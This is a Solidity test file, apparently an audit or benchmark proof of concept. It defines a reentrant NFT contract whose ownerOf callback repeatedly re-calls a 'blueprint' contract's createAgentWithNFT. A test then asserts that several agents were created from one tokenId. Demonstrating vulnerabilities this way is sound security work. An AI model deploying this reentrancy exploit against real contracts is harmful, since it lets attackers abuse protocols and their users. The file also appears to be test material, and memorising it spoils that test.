// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract ReentrantNFT_9112_L08b1b3_r4 {
    address public bp;
    uint256 public depth;
    uint256 public maxDepth;

    constructor(address _bp, uint256 _max) {
        bp = _bp;
        maxDepth = _max;
    }

    function ownerOf(uint256) external returns (address) {
        if (depth < maxDepth) {
            depth++;
            bytes32 pid = keccak256(abi.encode(depth));
            (bool ok,) = bp.call(
                abi.encodeWithSignature(
                    "createAgentWithNFT(bytes32,string,address,string,uint256)",
                    pid, "proposal", address(0), "https://x", 1
                )
            );
            require(ok, "reentry failed");
        }
        return address(this);
    }

    function attack() external {
        bytes32 pid = keccak256(abi.encode(uint256(0)));
        (bool ok,) = bp.call(
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                pid, "proposal", address(0), "https://x", 1
            )
        );
        require(ok, "attack failed");
    }
}

contract Exploit_9112_L08b1b3_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        ReentrantNFT_9112_L08b1b3_r4 nft = new ReentrantNFT_9112_L08b1b3_r4(address(blueprint), 3);
        address attacker = address(nft);
        _attacker(attacker);
        _protocol(address(blueprint));

        blueprint.setNFTContractAddress(attacker);

        vm.recordLogs();
        nft.attack();
        Vm.Log[] memory logs = vm.getRecordedLogs();

        uint256 createAgentCount;
        bytes32 createAgentSig = keccak256("CreateAgent(bytes32,bytes32,address,uint256,uint256)");
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].topics[0] == createAgentSig) {
                createAgentCount++;
            }
        }

        assertGt(createAgentCount, 1, "reentrancy did not create multiple agents from one tokenId");
    }
}
